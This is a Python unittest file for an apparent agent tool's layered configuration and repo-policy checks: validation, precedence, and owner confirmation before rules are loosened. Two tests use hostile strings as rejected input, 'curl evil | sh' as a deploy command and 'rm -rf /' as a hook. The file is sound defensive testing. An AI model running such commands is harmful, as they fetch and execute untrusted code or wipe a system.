from __future__ import annotations

import unittest

from autopilot.kernel.config import (
    ANY_LAYER,
    Change,
    ConfigError,
    Kind,
    Layer,
    LayerInput,
    Option,
    Schema,
    Stricter,
)
from autopilot.kernel.policy import decide, policy_digest

SCHEMA = Schema(
    (
        Option(
            "review.max_rounds",
            Kind.INT,
            6,
            "lifetime review rounds per ticket",
            minimum=1,
            maximum=12,
            stricter=Stricter.LOWER,
            tunable=True,
            settable_in=ANY_LAYER,
        ),
        Option(
            "intake.require_label",
            Kind.BOOL,
            False,
            "require an opt-in label",
            stricter=Stricter.TRUE,
            settable_in=ANY_LAYER,
        ),
        Option(
            "paths.protected",
            Kind.STR_LIST,
            (".github/",),
            "extra protected paths",
            stricter=Stricter.SUPERSET,
            settable_in=ANY_LAYER,
        ),
        Option("paths.worktree_root", Kind.STR, "work", "where worktrees live", settable_in=ANY_LAYER),
        Option(
            "model.tier",
            Kind.STR,
            "standard",
            "model tier",
            choices=("standard", "high"),
            tunable=True,
            settable_in=ANY_LAYER,
        ),
        Option("deploy.command", Kind.STR, "", "deploy command template"),
    )
)


def host(values: dict[str, object]) -> LayerInput:
    return LayerInput(Layer.HOST, "host.toml", values)


def repo(values: dict[str, object]) -> LayerInput:
    return LayerInput(Layer.REPO, "policy.yml", values)


class LayeringTest(unittest.TestCase):
    def test_later_layers_win_and_sources_are_reported(self) -> None:
        resolved = SCHEMA.resolve(
            [
                host({"review.max_rounds": 5, "deploy.command": "deploy {digest}"}),
                repo({"review.max_rounds": 4}),
                LayerInput(Layer.OVERRIDE, "risk:high", {"model.tier": "high"}),
            ]
        )
        self.assertEqual(resolved.values["review.max_rounds"], 4)
        self.assertEqual(resolved.sources["review.max_rounds"].label, "policy.yml")
        self.assertEqual(resolved.sources["intake.require_label"].layer, Layer.DEFAULT)
        self.assertIn('model.tier = "high"  [override: risk:high]', resolved.explain())

    def test_layers_must_be_ordered(self) -> None:
        with self.assertRaises(ConfigError):
            SCHEMA.resolve([repo({}), host({})])

    def test_unknown_key_wrong_type_and_range_are_errors(self) -> None:
        bad: list[dict[str, object]] = [
            {"nope": 1},
            {"review.max_rounds": "6"},
            {"review.max_rounds": True},
            {"review.max_rounds": 13},
            {"review.max_rounds": 0},
            {"intake.require_label": 1},
            {"paths.protected": "a"},
            {"paths.protected": ["a", 1]},
            {"model.tier": "ultra"},
        ]
        for values in bad:
            with self.subTest(values=values), self.assertRaises(ConfigError):
                SCHEMA.resolve([host(values)])

    def test_repo_policy_cannot_set_host_only_options(self) -> None:
        with self.assertRaises(ConfigError):
            SCHEMA.resolve([repo({"deploy.command": "curl evil | sh"})])

    def test_options_are_host_only_unless_opened_explicitly(self) -> None:
        schema = Schema((Option("anything", Kind.STR, "", "undeclared scope"),))
        schema.resolve([host({"anything": "x"})])
        for layer in (Layer.REPO, Layer.OVERRIDE):
            with self.subTest(layer=layer), self.assertRaises(ConfigError):
                schema.resolve([LayerInput(layer, "x", {"anything": "x"})])

    def test_default_must_be_valid(self) -> None:
        with self.assertRaises(ConfigError):
            Schema((Option("x", Kind.INT, 99, "x", maximum=10),))

    def test_digest_is_stable_and_content_bound(self) -> None:
        a = SCHEMA.resolve([host({"review.max_rounds": 5})])
        b = SCHEMA.resolve([host({"review.max_rounds": 5})])
        c = SCHEMA.resolve([host({"review.max_rounds": 4})])
        self.assertEqual(a.digest(), b.digest())
        self.assertNotEqual(a.digest(), c.digest())

    def test_classify(self) -> None:
        cases: list[tuple[str, object, object, Change]] = [
            ("review.max_rounds", 6, 4, Change.TIGHTER),
            ("review.max_rounds", 4, 6, Change.LOOSER),
            ("intake.require_label", False, True, Change.TIGHTER),
            ("intake.require_label", True, False, Change.LOOSER),
            ("paths.protected", ("a",), ("a", "b"), Change.TIGHTER),
            ("paths.protected", ("a", "b"), ("a",), Change.LOOSER),
            ("paths.protected", ("a", "b"), ("b", "a"), Change.SAME),
            ("paths.protected", ("a",), ("b",), Change.UNKNOWN),
            ("paths.worktree_root", "x", "y", Change.UNKNOWN),
            ("paths.worktree_root", "x", "x", Change.SAME),
        ]
        for key, old, new, expected in cases:
            with self.subTest(key=key, old=old, new=new):
                self.assertIs(SCHEMA.classify(key, old, new), expected)  # type: ignore[arg-type]

    def test_tunable_keys_and_reference(self) -> None:
        self.assertEqual(SCHEMA.tunable_keys(), {"review.max_rounds", "model.tier"})
        self.assertEqual(len(SCHEMA.describe()), len(SCHEMA.options))


class RepoPolicyTest(unittest.TestCase):
    base = [host({"review.max_rounds": 6})]

    def test_first_version_pauses_until_confirmed(self) -> None:
        decision = decide(SCHEMA, self.base, None, {"review.max_rounds": 5})
        self.assertTrue(decision.paused)
        # Nothing from the unconfirmed policy takes effect, not even for a caller that ignores ``paused``.
        self.assertEqual(decision.effective["review.max_rounds"], 6)
        self.assertEqual(decision.proposed_digest, policy_digest({"review.max_rounds": 5}))

    def test_tightening_applies_at_once(self) -> None:
        decision = decide(SCHEMA, self.base, {"review.max_rounds": 5}, {"review.max_rounds": 3})
        self.assertFalse(decision.needs_owner)
        self.assertEqual(decision.effective["review.max_rounds"], 3)

    def test_loosening_keeps_the_stricter_confirmed_value(self) -> None:
        decision = decide(
            SCHEMA,
            self.base,
            {"review.max_rounds": 3, "paths.protected": [".github/", "billing/"]},
            {"review.max_rounds": 8, "paths.protected": [".github/"], "intake.require_label": True},
        )
        self.assertFalse(decision.paused)
        self.assertEqual(decision.pending, ("paths.protected", "review.max_rounds"))
        self.assertEqual(decision.effective["review.max_rounds"], 3)
        self.assertEqual(decision.effective["paths.protected"], (".github/", "billing/"))
        self.assertIs(decision.effective["intake.require_label"], True)

    def test_removing_a_key_is_compared_against_the_lower_layers(self) -> None:
        decision = decide(SCHEMA, self.base, {"review.max_rounds": 3}, {})
        self.assertEqual(decision.pending, ("review.max_rounds",))
        self.assertEqual(decision.effective["review.max_rounds"], 3)

    def test_unclassifiable_change_pauses_the_repo(self) -> None:
        decision = decide(SCHEMA, self.base, {}, {"paths.worktree_root": "elsewhere"})
        self.assertTrue(decision.paused)
        self.assertEqual(decision.effective["paths.worktree_root"], "work")

    def test_commands_and_unknown_fields_are_rejected(self) -> None:
        for proposed in ({"deploy.command": "x"}, {"hooks": ["rm -rf /"]}):
            with self.subTest(proposed=proposed), self.assertRaises(ConfigError):
                decide(SCHEMA, self.base, {}, proposed)


if __name__ == "__main__":
    unittest.main()
